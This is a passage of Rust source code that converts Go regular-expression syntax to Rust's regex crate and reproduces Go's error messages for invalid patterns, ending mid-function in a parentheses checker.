use std::{
    collections::{HashMap, HashSet},
    error::Error,
    fmt, fs, io,
    path::{Path, PathBuf},
    sync::LazyLock,
};

use base64::{
    Engine as _,
    engine::general_purpose::{STANDARD, STANDARD_NO_PAD, URL_SAFE, URL_SAFE_NO_PAD},
};
use http::{HeaderMap, Method, Uri};
use percent_encoding::{percent_decode, percent_decode_str};
use regex::{Regex, RegexBuilder};
use regex_syntax::ParserBuilder;
use serde::{Deserialize, Serialize, Serializer, de};

pub type Files = Vec<(PathBuf, Vec<u8>)>;
pub const GO_REGEX_NEST_LIMIT: u32 = 1000;
pub const GO_REGEX_SIZE_LIMIT: usize = 128 << 20;
pub const MAX_RULE_PATTERN_BYTES: usize = 16 * 1024;
pub const MAX_BASE64_RULE_OVERLAP_BYTES: usize = MAX_RULE_PATTERN_BYTES.div_ceil(3) * 4 + 3;

const GO_UNICODE_PROPERTY_NAMES: &str = "adlam ahom anatolianhieroglyphs any arabic armenian ascii assigned avestan balinese bamum bassavah batak bengali bhaiksuki bopomofo brahmi braille buginese buhid c canadianaboriginal carian casedletter caucasianalbanian cc cf chakma cham cherokee chorasmian closepunctuation cn cntrl co combiningmark common connectorpunctuation control coptic cs cuneiform currencysymbol cypriot cyprominoan cyrillic dashpunctuation decimalnumber deseret devanagari digit divesakuru dogra duployan egyptianhieroglyphs elbasan elymaic enclosingmark ethiopic finalpunctuation format georgian glagolitic gothic grantha greek gujarati gunjalagondi gurmukhi han hangul hanifirohingya hanunoo hatran hebrew hiragana imperialaramaic inherited initialpunctuation inscriptionalpahlavi inscriptionalparthian javanese kaithi kannada katakana kawi kayahli kharoshthi khitansmallscript khmer khojki khudawadi l lao latin lc lepcha letter letternumber limbu lineara linearb lineseparator lisu ll lm lo lowercaseletter lt lu lycian lydian m mahajani makasar malayalam mandaic manichaean marchen mark masaramgondi mathsymbol mc me medefaidrin meeteimayek mendekikakui meroiticcursive meroitichieroglyphs miao mn modi modifierletter modifiersymbol mongolian mro multani myanmar n nabataean nagmundari nandinagari nd newa newtailue nko nl no nonspacingmark number nushu nyiakengpuachuehmong ogham olchiki oldhungarian olditalic oldnortharabian oldpermic oldpersian oldsogdian oldsoutharabian oldturkic olduyghur openpunctuation oriya osage osmanya other otherletter othernumber otherpunctuation othersymbol p pahawhhmong palmyrene paragraphseparator paucinhau pc pd pe pf phagspa phoenician pi po privateuse ps psalterpahlavi punct punctuation rejang runic s samaritan saurashtra sc separator sharada shavian siddham signwriting sinhala sk sm so sogdian sorasompeng soyombo spacingmark sundanese surrogate sylotinagri symbol syriac tagalog tagbanwa taile taitham taiviet takri tamil tangsa tangut telugu thaana thai tibetan tifinagh tirhuta titlecaseletter toto ugaritic unassigned uppercaseletter vai vithkuqi wancho warangciti yezidi yi z zanabazarsquare zl zp zs";
const GO_UNICODE_EXACT_PROPERTIES: &str = "C Cc Cf Cn Co Cs L LC Ll Lm Lo Lt Lu M Mc Me Mn N Nd Nl No P Pc Pd Pe Pf Pi Po Ps S Sc Sk Sm So Z Zl Zp Zs Adlam Ahom Anatolian_Hieroglyphs Arabic Armenian Avestan Balinese Bamum Bassa_Vah Batak Bengali Bhaiksuki Bopomofo Brahmi Braille Buginese Buhid Canadian_Aboriginal Carian Caucasian_Albanian Chakma Cham Cherokee Chorasmian Common Coptic Cuneiform Cypriot Cypro_Minoan Cyrillic Deseret Devanagari Dives_Akuru Dogra Duployan Egyptian_Hieroglyphs Elbasan Elymaic Ethiopic Georgian Glagolitic Gothic Grantha Greek Gujarati Gunjala_Gondi Gurmukhi Han Hangul Hanifi_Rohingya Hanunoo Hatran Hebrew Hiragana Imperial_Aramaic Inherited Inscriptional_Pahlavi Inscriptional_Parthian Javanese Kaithi Kannada Katakana Kawi Kayah_Li Kharoshthi Khitan_Small_Script Khmer Khojki Khudawadi Lao Latin Lepcha Limbu Linear_A Linear_B Lisu Lycian Lydian Mahajani Makasar Malayalam Mandaic Manichaean Marchen Masaram_Gondi Medefaidrin Meetei_Mayek Mende_Kikakui Meroitic_Cursive Meroitic_Hieroglyphs Miao Modi Mongolian Mro Multani Myanmar Nabataean Nag_Mundari Nandinagari New_Tai_Lue Newa Nko Nushu Nyiakeng_Puachue_Hmong Ogham Ol_Chiki Old_Hungarian Old_Italic Old_North_Arabian Old_Permic Old_Persian Old_Sogdian Old_South_Arabian Old_Turkic Old_Uyghur Oriya Osage Osmanya Pahawh_Hmong Palmyrene Pau_Cin_Hau Phags_Pa Phoenician Psalter_Pahlavi Rejang Runic Samaritan Saurashtra Sharada Shavian Siddham SignWriting Sinhala Sogdian Sora_Sompeng Soyombo Sundanese Syloti_Nagri Syriac Tagalog Tagbanwa Tai_Le Tai_Tham Tai_Viet Takri Tamil Tangsa Tangut Telugu Thaana Thai Tibetan Tifinagh Tirhuta Toto Ugaritic Vai Vithkuqi Wancho Warang_Citi Yezidi Yi Zanabazar_Square Any Assigned Ascii Lc";
const GO_UNICODE_CATEGORY_ALIASES: &str = "Cased_Letter Close_Punctuation Combining_Mark Connector_Punctuation Control Currency_Symbol Dash_Punctuation Decimal_Number Enclosing_Mark Final_Punctuation Format Initial_Punctuation Letter Letter_Number Line_Separator Lowercase_Letter Mark Math_Symbol Modifier_Letter Modifier_Symbol Nonspacing_Mark Number Open_Punctuation Other Other_Letter Other_Number Other_Punctuation Other_Symbol Paragraph_Separator Private_Use Punctuation Separator Space_Separator Spacing_Mark Surrogate Symbol Titlecase_Letter Unassigned Uppercase_Letter cntrl digit punct";
const GO_UNICODE_15_REST: &str = "[[\\P{Age=15.1}]&&[\\P{Age=16.0}]]";

fn canonical_go_unicode_name(name: &str) -> String {
    let mut first = true;
    name.chars()
        .filter(|ch| !matches!(ch, '_' | '-' | ' '))
        .map(|ch| {
            let result = if first {
                ch.to_ascii_uppercase()
            } else {
                ch.to_ascii_lowercase()
            };
            first = false;
            result
        })
        .collect()
}

fn valid_go_unicode_property(name: &str) -> bool {
    let exact = GO_UNICODE_EXACT_PROPERTIES
        .split_ascii_whitespace()
        .any(|valid| valid == name);
    let canonical = canonical_go_unicode_name(name);
    let alias = GO_UNICODE_CATEGORY_ALIASES
        .split_ascii_whitespace()
        .any(|valid| canonical_go_unicode_name(valid) == canonical);
    let normalized = canonical.to_ascii_lowercase();
    GO_UNICODE_PROPERTY_NAMES
        .split_ascii_whitespace()
        .any(|valid| valid == normalized)
        && (exact || alias)
}

pub fn go_regex_pattern(pattern: &str) -> String {
    let (pattern, invalid_capture_name) = normalize_go_capture_names(pattern);
    let (pattern, invalid_inline_flags) = normalize_go_inline_flags(&pattern);
    let (pattern, invalid_repeat_size) = normalize_go_repeat_syntax(&pattern);
    let mut output = String::with_capacity(pattern.len());
    let mut invalid_syntax = invalid_capture_name
        || invalid_inline_flags
        || invalid_repeat_size
        || has_invalid_go_unicode_properties(&pattern)
        || has_invalid_go_octal_escapes(&pattern)
        || has_rust_only_unicode_escapes(&pattern);
    let mut chars = pattern.chars().peekable();
    let mut in_class = false;
    let mut in_posix_class = false;
    let mut class_first = false;
    let mut previous_unescaped = None;
    while let Some(ch) = chars.next() {
        if ch == '\\' {
            let Some(next) = chars.next() else {
                output.push(ch);
                break;
            };
            if next == 'Q' {
                if in_class {
                    invalid_syntax = true;
                }
                let mut quoted = String::new();
                loop {
                    match chars.next() {
                        Some('\\') if chars.peek() == Some(&'E') => {
                            chars.next();
                            break;
                        }
                        Some(ch) => quoted.push(ch),
                        None => break,
                    }
                }
                for ch in quoted.chars() {
                    output.push_str(&format!(r"\x{{{:X}}}", ch as u32));
                }
                if in_class && !quoted.is_empty() {
                    class_first = false;
                }
                previous_unescaped = None;
                continue;
            }
            if matches!(next, '<' | '>') {
                output.push_str(if next == '<' { r"\x{3C}" } else { r"\x{3E}" });
                if in_class {
                    class_first = false;
                }
                previous_unescaped = None;
                continue;
            }
            if !in_class {
                let replacement = match next {
                    'b' => Some(r"(?-u:\b)"),
                    'B' => Some(r"(?-u:\B)"),
                    'w' => Some("[A-Za-z0-9_]"),
                    'W' => Some("[^A-Za-z0-9_]"),
                    'd' => Some("[0-9]"),
                    'D' => Some("[^0-9]"),
                    's' => Some(r"[\x09-\x0D ]"),
                    'S' => Some(r"[^\x09-\x0D ]"),
                    _ => None,
                };
                if let Some(replacement) = replacement {
                    output.push_str(replacement);
                    previous_unescaped = None;
                    continue;
                }
            } else {
                let replacement = match next {
                    'w' => Some("A-Za-z0-9_"),
                    'W' => Some("[^A-Za-z0-9_]"),
                    'd' => Some("0-9"),
                    'D' => Some("[^0-9]"),
                    's' => Some(r"\x09-\x0D "),
                    'S' => Some(r"[^\x09-\x0D ]"),
                    _ => None,
                };
                if let Some(replacement) = replacement {
                    output.push_str(replacement);
                    class_first = false;
                    previous_unescaped = None;
                    continue;
                }
            }
            if in_class && next == 'b' {
                invalid_syntax = true;
            }
            output.push('\\');
            output.push(next);
            if in_class {
                class_first = false;
            }
            previous_unescaped = None;
            continue;
        }
        let opens_class = ch == '[' && !in_class;
        if ch == '[' {
            if in_class && chars.peek() == Some(&':') {
                in_posix_class = true;
            } else if !in_class {
                in_class = true;
                class_first = true;
            }
        } else if ch == ']' {
            if in_posix_class && previous_unescaped == Some(':') {
                in_posix_class = false;
                class_first = false;
            } else if in_class && class_first {
                class_first = false;
            } else if in_class {
                in_class = false;
                class_first = false;
            }
        }
        output.push(ch);
        if in_class && !opens_class && !(class_first && ch == '^') {
            class_first = false;
        }
        previous_unescaped = Some(ch);
    }
    if !invalid_syntax && has_invalid_nested_repeat_size(&output) {
        invalid_syntax = true;
    }
    if invalid_syntax {
        output.push_str("\\");
    }
    normalize_go_unicode_version(&output)
}

fn normalize_go_unicode_version(pattern: &str) -> String {
    let chars = pattern.chars().collect::<Vec<_>>();
    let mut output = String::with_capacity(pattern.len());
    let mut index = 0;
    while index < chars.len() {
        if chars[index] != '\\' {
            output.push(chars[index]);
            index += 1;
            continue;
        }
        let Some(&kind) = chars.get(index + 1) else {
            output.push('\\');
            break;
        };
        if !matches!(kind, 'p' | 'P') {
            output.push('\\');
            output.push(kind);
            index += 2;
            if kind == 'x' && chars.get(index) == Some(&'{') {
                while index < chars.len() {
                    output.push(chars[index]);
                    index += 1;
                    if chars[index - 1] == '}' {
                        break;
                    }
                }
            }
            continue;
        }
        let (raw_name, next_index) = if chars.get(index + 2) == Some(&'{') {
            let start = index + 3;
            let Some(offset) = chars[start..].iter().position(|&ch| ch == '}') else {
                output.extend(chars[index..].iter());
                break;
            };
            (
                chars[start..start + offset].iter().collect::<String>(),
                start + offset + 1,
            )
        } else if let Some(&name) = chars.get(index + 2) {
            (name.to_string(), index + 3)
        } else {
            output.extend(chars[index..].iter());
            break;
        };
        let starts_negated = raw_name.starts_with('^');
        let name = raw_name.strip_prefix('^').unwrap_or(&raw_name);
        let canonical = canonical_go_unicode_name(name).to_ascii_lowercase();
        let negated = (kind == 'P') ^ starts_negated;
        if matches!(canonical.as_str(), "any" | "ascii") {
            output.push_str(if negated { r"\P{" } else { r"\p{" });
            output.push_str(&canonical);
            output.push('}');
        } else if matches!(canonical.as_str(), "c" | "cn" | "other" | "unassigned") {
            if negated {
                output.push_str("[[\\P{");
                output.push_str(&canonical);
                output.push_str("}]&&");
                output.push_str(GO_UNICODE_15_REST);
                output.push(']');
            } else {
                output.push_str("[\\p{");
                output.push_str(&canonical);
                output.push_str("}\\p{Age=15.1}\\p{Age=16.0}]");
            }
        } else if negated {
            output.push_str("[\\P{");
            output.push_str(&canonical);
            output.push_str("}\\p{Age=15.1}\\p{Age=16.0}]");
        } else {
            output.push_str("[[\\p{");
            output.push_str(&canonical);
            output.push_str("}]&&");
            output.push_str(GO_UNICODE_15_REST);
            output.push(']');
        }
        index = next_index;
    }
    output
}

pub fn go_regex_error(pattern: &str, error: regex::Error) -> String {
    let mut rewrite_errors = [
        go_invalid_repeat_size(pattern)
            .map(|(offset, expression)| (offset, "invalid repeat count", expression)),
        go_repeat_parse_error(pattern),
        invalid_go_nested_repeat_size(pattern)
            .map(|(offset, expression)| (offset, "invalid repeat count", expression)),
        invalid_go_unicode_property(pattern)
            .map(|(offset, expression)| (offset, "invalid character class range", expression)),
        invalid_go_posix_class(pattern)
            .map(|(offset, expression)| (offset, "invalid character class range", expression)),
        invalid_go_capture_name(pattern)
            .map(|(offset, expression)| (offset, "invalid named capture", expression)),
        invalid_go_inline_flags(pattern)
            .map(|(offset, expression)| (offset, "invalid or unsupported Perl syntax", expression)),
        invalid_go_escape(pattern).map(|(offset, code, expression)| (offset, code, expression)),
        invalid_go_class_range(pattern)
            .map(|(offset, expression)| (offset, "invalid character class range", expression)),
        invalid_go_character_class(pattern),
        invalid_go_parentheses(pattern),
    ]
    .into_iter()
    .flatten()
    .collect::<Vec<_>>();
    if !rewrite_errors.is_empty() {
        rewrite_errors.sort_by_key(|(offset, _, _)| *offset);
        let (_, code, expression) = rewrite_errors.remove(0);
        return format!("error parsing regexp: {code}: `{expression}`");
    }
    if matches!(&error, regex::Error::CompiledTooBig(_)) {
        return format!("error parsing regexp: expression too large: `{pattern}`");
    }
    let mut parser = regex_syntax::ParserBuilder::new();
    parser.octal(true).nest_limit(GO_REGEX_NEST_LIMIT);
    match parser.build().parse(pattern) {
        Err(regex_syntax::Error::Parse(error)) => {
            if matches!(
                error.kind(),
                regex_syntax::ast::ErrorKind::RepetitionMissing
            ) && let Some(expression) = previous_go_repeat(pattern, error.span().start.offset)
            {
                return format!(
                    "error parsing regexp: invalid nested repetition operator: `{expression}`"
                );
            }
            let code = match error.kind() {
                regex_syntax::ast::ErrorKind::ClassEscapeInvalid
                | regex_syntax::ast::ErrorKind::EscapeHexEmpty
                | regex_syntax::ast::ErrorKind::EscapeHexInvalid
                | regex_syntax::ast::ErrorKind::EscapeHexInvalidDigit
                | regex_syntax::ast::ErrorKind::EscapeUnexpectedEof
                | regex_syntax::ast::ErrorKind::EscapeUnrecognized => "invalid escape sequence",
                regex_syntax::ast::ErrorKind::ClassRangeInvalid
                | regex_syntax::ast::ErrorKind::ClassRangeLiteral => {
                    "invalid character class range"
                }
                regex_syntax::ast::ErrorKind::ClassUnclosed => "missing closing ]",
                regex_syntax::ast::ErrorKind::DecimalEmpty
                | regex_syntax::ast::ErrorKind::DecimalInvalid
                | regex_syntax::ast::ErrorKind::RepetitionCountInvalid
                | regex_syntax::ast::ErrorKind::RepetitionCountDecimalEmpty
                | regex_syntax::ast::ErrorKind::RepetitionCountUnclosed => "invalid repeat count",
                regex_syntax::ast::ErrorKind::FlagDanglingNegation
                | regex_syntax::ast::ErrorKind::FlagDuplicate { .. }
                | regex_syntax::ast::ErrorKind::FlagRepeatedNegation { .. }
                | regex_syntax::ast::ErrorKind::FlagUnexpectedEof
                | regex_syntax::ast::ErrorKind::FlagUnrecognized
                | regex_syntax::ast::ErrorKind::UnsupportedLookAround => {
                    "invalid or unsupported Perl syntax"
                }
                regex_syntax::ast::ErrorKind::GroupNameDuplicate { .. }
                | regex_syntax::ast::ErrorKind::GroupNameEmpty
                | regex_syntax::ast::ErrorKind::GroupNameInvalid
                | regex_syntax::ast::ErrorKind::GroupNameUnexpectedEof => "invalid named capture",
                regex_syntax::ast::ErrorKind::GroupUnclosed => "missing closing )",
                regex_syntax::ast::ErrorKind::GroupUnopened => "unexpected )",
                regex_syntax::ast::ErrorKind::NestLimitExceeded(_) => "expression nests too deeply",
                regex_syntax::ast::ErrorKind::RepetitionMissing => {
                    "missing argument to repetition operator"
                }
                regex_syntax::ast::ErrorKind::SpecialWordBoundaryUnclosed
                | regex_syntax::ast::ErrorKind::SpecialWordBoundaryUnrecognized
                | regex_syntax::ast::ErrorKind::SpecialWordOrRepetitionUnexpectedEof
                | regex_syntax::ast::ErrorKind::UnsupportedBackreference => {
                    "invalid escape sequence"
                }
                regex_syntax::ast::ErrorKind::CaptureLimitExceeded => "expression too large",
                _ => return error.to_string(),
            };
            let expression = if matches!(
                error.kind(),
                regex_syntax::ast::ErrorKind::GroupUnclosed
                    | regex_syntax::ast::ErrorKind::GroupUnopened
                    | regex_syntax::ast::ErrorKind::NestLimitExceeded(_)
                    | regex_syntax::ast::ErrorKind::CaptureLimitExceeded
            ) {
                pattern
            } else if matches!(
                error.kind(),
                regex_syntax::ast::ErrorKind::EscapeUnexpectedEof
            ) {
                ""
            } else {
                let span = error.span();
                pattern
                    .get(span.start.offset..span.end.offset)
                    .unwrap_or(pattern)
            };
            return format!("error parsing regexp: {code}: `{expression}`");
        }
        Err(regex_syntax::Error::Translate(error)) => {
            let code = match error.kind() {
                regex_syntax::hir::ErrorKind::InvalidUtf8 => "invalid UTF-8",
                regex_syntax::hir::ErrorKind::UnicodePropertyNotFound
                | regex_syntax::hir::ErrorKind::UnicodePropertyValueNotFound => {
                    "invalid character class range"
                }
                _ => return error.to_string(),
            };
            let span = error.span();
            let expression = pattern
                .get(span.start.offset..span.end.offset)
                .unwrap_or(pattern);
            return format!("error parsing regexp: {code}: `{expression}`");
        }
        Err(_) => return error.to_string(),
        Ok(_) => return error.to_string(),
    }
}

fn invalid_go_unicode_property(pattern: &str) -> Option<(usize, String)> {
    let chars = pattern.chars().collect::<Vec<_>>();
    let mut index = 0;
    let mut in_class = false;
    let mut in_posix_class = false;
    let mut previous_unescaped = None;
    while index < chars.len() {
        if chars[index] == '\\' {
            let Some(&next) = chars.get(index + 1) else {
                break;
            };
            if next == 'Q' && !in_class {
                index += 2;
                while index < chars.len() {
                    if chars[index] == '\\' && chars.get(index + 1) == Some(&'E') {
                        index += 2;
                        break;
                    }
                    index += 1;
                }
                previous_unescaped = None;
                continue;
            }
            if matches!(next, 'p' | 'P') {
                let (end, name) = if chars.get(index + 2) == Some(&'{') {
                    let start = index + 3;
                    let Some(offset) = chars[start..].iter().position(|&ch| ch == '}') else {
                        return Some((index, chars[index..].iter().collect()));
                    };
                    let end = start + offset + 1;
                    (end, chars[start..start + offset].iter().collect::<String>())
                } else if let Some(&name) = chars.get(index + 2) {
                    (index + 3, name.to_string())
                } else {
                    return Some((index, chars[index..].iter().collect()));
                };
                let name = name.strip_prefix('^').unwrap_or(&name);
                if !valid_go_unicode_property(name) {
                    return Some((index, chars[index..end].iter().collect()));
                }
                index = end;
                previous_unescaped = None;
                continue;
            }
            index += 2;
            previous_unescaped = None;
            continue;
        }
        if chars[index] == '[' {
            if in_class && chars.get(index + 1) == Some(&':') {
                in_posix_class = true;
            } else if !in_class {
                in_class = true;
            }
        } else if chars[index] == ']' {
            if in_posix_class && previous_unescaped == Some(':') {
                in_posix_class = false;
            } else if in_class {
                in_class = false;
            }
        }
        previous_unescaped = Some(chars[index]);
        index += 1;
    }
    None
}

fn invalid_go_posix_class(pattern: &str) -> Option<(usize, String)> {
    const POSIX_CLASSES: &[&str] = &[
        "alnum", "alpha", "ascii", "blank", "cntrl", "digit", "graph", "lower", "print", "punct",
        "space", "upper", "word", "xdigit", "^alnum", "^alpha", "^ascii", "^blank", "^cntrl",
        "^digit", "^graph", "^lower", "^print", "^punct", "^space", "^upper", "^word", "^xdigit",
    ];
    let chars = pattern.chars().collect::<Vec<_>>();
    let mut index = 0;
    let mut in_class = false;
    let mut class_first = false;
    while index < chars.len() {
        if chars[index] == '\\' {
            if chars.get(index + 1) == Some(&'Q') && !in_class {
                index += 2;
                while index < chars.len() {
                    if chars[index] == '\\' && chars.get(index + 1) == Some(&'E') {
                        index += 2;
                        break;
                    }
                    index += 1;
                }
            } else {
                index += 2;
            }
            continue;
        }
        if in_class && chars[index] == '[' && chars.get(index + 1) == Some(&':') {
            if let Some(relative_end) = chars[index + 2..]
                .windows(2)
                .position(|pair| pair == [':', ']'])
            {
                let end = index + 2 + relative_end + 2;
                let name = chars[index + 2..end - 2].iter().collect::<String>();
                if !POSIX_CLASSES.contains(&name.as_str()) {
                    return Some((index, chars[index..end].iter().collect()));
                }
                index = end;
                class_first = false;
                continue;
            }
        }
        match chars[index] {
            '[' if !in_class => {
                in_class = true;
                class_first = true;
            }
            ']' if in_class && class_first => class_first = false,
            ']' if in_class => in_class = false,
            ch if in_class && !(class_first && ch == '^') => class_first = false,
            _ => {}
        }
        index += 1;
    }
    None
}

fn invalid_go_capture_name(pattern: &str) -> Option<(usize, String)> {
    let chars = pattern.chars().collect::<Vec<_>>();
    let mut index = 0;
    let mut in_class = false;
    let mut in_posix_class = false;
    let mut class_first = false;
    let mut previous_unescaped = None;
    while index < chars.len() {
        if chars[index] == '\\' {
            if chars.get(index + 1) == Some(&'Q') && !in_class {
                index += 2;
                while index < chars.len() {
                    if chars[index] == '\\' && chars.get(index + 1) == Some(&'E') {
                        index += 2;
                        break;
                    }
                    index += 1;
                }
            } else {
                index += 2;
            }
            previous_unescaped = None;
            continue;
        }
        if !in_class && chars[index] == '(' && chars.get(index + 1) == Some(&'?') {
            let name_start = if chars.get(index + 2) == Some(&'P')
                && chars.get(index + 3) == Some(&'<')
                && chars.len() > index + 4
            {
                Some(index + 4)
            } else if chars.get(index + 2) == Some(&'<') && chars.len() > index + 3 {
                Some(index + 3)
            } else {
                None
            };
            if let Some(name_start) = name_start {
                let Some(name_offset) = chars[name_start..].iter().position(|&ch| ch == '>') else {
                    return Some((index, chars[index..].iter().collect()));
                };
                let name_end = name_start + name_offset;
                let name = &chars[name_start..name_end];
                if name.is_empty()
                    || name
                        .iter()
                        .any(|ch| !ch.is_ascii_alphanumeric() && *ch != '_')
                {
                    return Some((index, chars[index..=name_end].iter().collect()));
                }
            }
        }
        if chars[index] == '[' {
            if in_class && chars.get(index + 1) == Some(&':') {
                in_posix_class = true;
            } else if !in_class {
                in_class = true;
                class_first = true;
            }
        } else if chars[index] == ']' {
            if in_posix_class && previous_unescaped == Some(':') {
                in_posix_class = false;
                class_first = false;
            } else if in_class && class_first {
                class_first = false;
            } else if in_class {
                in_class = false;
                class_first = false;
            }
        }
        if in_class && !(class_first && chars[index] == '^') {
            class_first = false;
        }
        previous_unescaped = Some(chars[index]);
        index += 1;
    }
    None
}

fn invalid_go_inline_flags(pattern: &str) -> Option<(usize, String)> {
    let chars = pattern.chars().collect::<Vec<_>>();
    let mut index = 0;
    let mut in_class = false;
    let mut in_posix_class = false;
    let mut previous_unescaped = None;
    while index < chars.len() {
        if chars[index] == '\\' {
            if chars.get(index + 1) == Some(&'Q') && !in_class {
                index += 2;
                while index < chars.len() {
                    if chars[index] == '\\' && chars.get(index + 1) == Some(&'E') {
                        index += 2;
                        break;
                    }
                    index += 1;
                }
                previous_unescaped = None;
                continue;
            }
            index += 2;
            previous_unescaped = None;
            continue;
        }
        if !in_class && chars[index] == '(' && chars.get(index + 1) == Some(&'?') {
            let named_capture = (chars.get(index + 2) == Some(&'P')
                && chars.get(index + 3) == Some(&'<')
                && chars.len() > index + 4)
                || (chars.get(index + 2) == Some(&'<') && chars.len() > index + 3);
            if named_capture {
                if let Some(name_end) = chars[index..].iter().position(|&ch| ch == '>') {
                    index += name_end + 1;
                    previous_unescaped = None;
                    continue;
                }
                return None;
            }
            let mut cursor = index + 2;
            let mut negated = false;
            let mut saw_flag = false;
            while cursor < chars.len() {
                match chars[cursor] {
                    'i' | 'm' | 's' | 'U' => {
                        saw_flag = true;
                        cursor += 1;
                    }
                    '-' if !negated => {
                        negated = true;
                        saw_flag = false;
                        cursor += 1;
                    }
                    ':' | ')' if !negated || saw_flag => break,
                    _ => return Some((index, chars[index..=cursor].iter().collect())),
                }
            }
            if cursor == chars.len() || negated && !saw_flag {
                let end = (cursor + 1).min(chars.len());
                return Some((index, chars[index..end].iter().collect()));
            }
            index = cursor + 1;
            previous_unescaped = None;
            continue;
        }
        if chars[index] == '[' {
            if in_class && chars.get(index + 1) == Some(&':') {
                in_posix_class = true;
            } else if !in_class {
                in_class = true;
            }
        } else if chars[index] == ']' {
            if in_posix_class && previous_unescaped == Some(':') {
                in_posix_class = false;
            } else if in_class {
                in_class = false;
            }
        }
        previous_unescaped = Some(chars[index]);
        index += 1;
    }
    None
}

fn invalid_go_escape(pattern: &str) -> Option<(usize, &'static str, String)> {
    let chars = pattern.chars().collect::<Vec<_>>();
    let mut index = 0;
    let mut in_class = false;
    let mut in_posix_class = false;
    let mut class_first = false;
    let mut previous_unescaped = None;
    let mut class_previous_simple = false;
    let mut class_range_pending = false;
    while index < chars.len() {
        if chars[index] == '\\' {
            let Some(&escaped) = chars.get(index + 1) else {
                return Some((
                    index,
                    "trailing backslash at end of expression",
                    String::new(),
                ));
            };
            if escaped == 'Q' && !in_class {
                index += 2;
                while index < chars.len() {
                    if chars[index] == '\\' && chars.get(index + 1) == Some(&'E') {
                        index += 2;
                        break;
                    }
                    index += 1;
                }
                previous_unescaped = None;
                continue;
            }
            if in_class
                && class_range_pending
                && matches!(escaped, 'd' | 'D' | 's' | 'S' | 'w' | 'W' | 'p' | 'P')
            {
                return Some((
                    index,
                    "invalid escape sequence",
                    chars[index..(index + 2).min(chars.len())].iter().collect(),
                ));
            }
            if matches!(escaped, 'p' | 'P') {
                let end = if chars.get(index + 2) == Some(&'{') {
                    chars[index + 3..]
                        .iter()
                        .position(|&ch| ch == '}')
                        .map(|offset| index + 4 + offset)
                } else if chars.get(index + 2).is_some() {
                    Some(index + 3)
                } else {
                    None
                };
                if let Some(end) = end {
                    index = end;
                    previous_unescaped = None;
                    if in_class {
                        class_previous_simple = false;
                    }
                    class_range_pending = false;
                    continue;
                }
            }
            if escaped == 'x' {
                if chars.get(index + 2) == Some(&'{') {
                    let mut cursor = index + 3;
                    let digits_start = cursor;
                    let mut value = 0_u32;
                    while let Some(ch) = chars.get(cursor).and_then(|ch| ch.to_digit(16)) {
                        value = value.saturating_mul(16).saturating_add(ch);
                        cursor += 1;
                        if value > 0x10ffff {
                            break;
                        }
                    }
                    if cursor == digits_start || chars.get(cursor) != Some(&'}') || value > 0x10ffff
                    {
                        let end = if chars.get(cursor) == Some(&'}') || cursor < chars.len() {
                            cursor + 1
                        } else {
                            cursor.max((index + 3).min(chars.len()))
                        };
                        return Some((
                            index,
                            "invalid escape sequence",
                            chars[index..end].iter().collect(),
                        ));
                    }
                    index = cursor + 1;
                    previous_unescaped = None;
                    class_previous_simple = in_class;
                    class_range_pending = false;
                    continue;
                }
                if !chars
                    .get(index + 2)
                    .is_some_and(|ch| ch.is_ascii_hexdigit())
                    || !chars
                        .get(index + 3)
                        .is_some_and(|ch| ch.is_ascii_hexdigit())
                {
                    let end = (index + 4).min(chars.len());
                    return Some((
                        index,
                        "invalid escape sequence",
                        chars[index..end].iter().collect(),
                    ));
                }
                index += 4;
                previous_unescaped = None;
                class_previous_simple = in_class;
                class_range_pending = false;
                continue;
            }

            let mut octal_end = index + 2;
            if matches!(escaped, '0'..='7') {
                while octal_end < (index + 4).min(chars.len())
                    && matches!(chars[octal_end], '0'..='7')
                {
                    octal_end += 1;
                }
            }
            let valid = match escaped {
                'a' | 'f' | 'n' | 'r' | 't' | 'v' | 'd' | 'D' | 's' | 'S' | 'w' | 'W' | 'p'
                | 'P' => true,
                '0' => true,
                '1'..='7' => chars
                    .get(index + 2)
                    .is_some_and(|ch| matches!(ch, '0'..='7')),
                'A' | 'B' | 'z' => !in_class,
                'b' => !in_class,
                'C' | 'u' | 'U' | '8' | '9' => false,
                ch if ch.is_ascii_alphanumeric() => false,
                ch if ch.is_ascii() => true,
                _ => false,
            };
            if !valid {
                return Some((
                    index,
                    "invalid escape sequence",
                    chars[index..(index + 2).min(chars.len())].iter().collect(),
                ));
            }

            let end = if matches!(escaped, '0'..='7') {
                octal_end
            } else {
                index + 2
            };
            index = end;
            previous_unescaped = None;
            if in_class {
                class_previous_simple =
                    !matches!(escaped, 'd' | 'D' | 's' | 'S' | 'w' | 'W' | 'p' | 'P');
            }
            class_range_pending = false;
            continue;
        }
        if chars[index] == '[' {
            if in_class && chars.get(index + 1) == Some(&':') {
                in_posix_class = true;
                class_previous_simple = false;
            } else if !in_class {
                in_class = true;
                class_first = true;
                class_previous_simple = false;
            }
        } else if chars[index] == ']' {
            if in_posix_class && previous_unescaped == Some(':') {
                in_posix_class = false;
                class_first = false;
                class_previous_simple = false;
            } else if in_class && class_first {
                class_first = false;
                class_previous_simple = true;
            } else if in_class {
                in_class = false;
                class_first = false;
                class_previous_simple = false;
            }
        }
        if in_class && !in_posix_class && chars[index] != '[' && chars[index] != ']' {
            if chars[index] == '-' {
                class_range_pending = class_previous_simple;
                class_previous_simple = !class_previous_simple;
            } else if class_first && chars[index] == '^' {
                class_previous_simple = false;
                class_range_pending = false;
            } else {
                class_previous_simple = true;
                class_range_pending = false;
            }
        }
        if in_class && !(class_first && chars[index] == '^') {
            class_first = false;
        }
        previous_unescaped = Some(chars[index]);
        index += 1;
    }
    None
}

fn invalid_go_parentheses(pattern: &str) -> Option<(usize, &'static str, String)> {
    let chars = pattern.chars().collect::<Vec<_>>();
    let mut index = 0;
    let mut in_class = false;
    let mut in_posix_class = false;
    let mut class_first = false;
    let mut previous_unescaped = None;
    let mut open_parens = Vec::new();
    while index < chars.len() {
        if chars[index] == '\\' {
            if chars.get(index + 1) == Some(&'Q') && !in_class {
                index += 2;
                while index < chars.len() {
                    if chars[index] == '\\' && chars.get(index + 1) == Some(&'E') {
                        index += 2;
                        break;
                    }
                    index += 1;
                }
            } else {
                index += 2;
            }
            previous_unescaped = None;
            continue;
        }
        if in_class && chars[index] == '[' && chars.get(index + 1) == Some(&':') {
            in_posix_class = true;
        } else if !in_class && chars[index] == '[' {
            in_class = true;
            class_first = true;
        } else if chars[index] == ']' {
            if in_posix_class && previous_unescaped == Some(':') {
                in_posix_class = false;
                class_first = false;
            } else if in_class && class_first {
                class_first = false;
            } else if in_class && !in_posix_class {
                in_class = false;
            }
        }
        if !in_class {
            match chars[index] {
                '(' => open_parens.push(index),
                ')' if open_parens.pop().is_none() => {
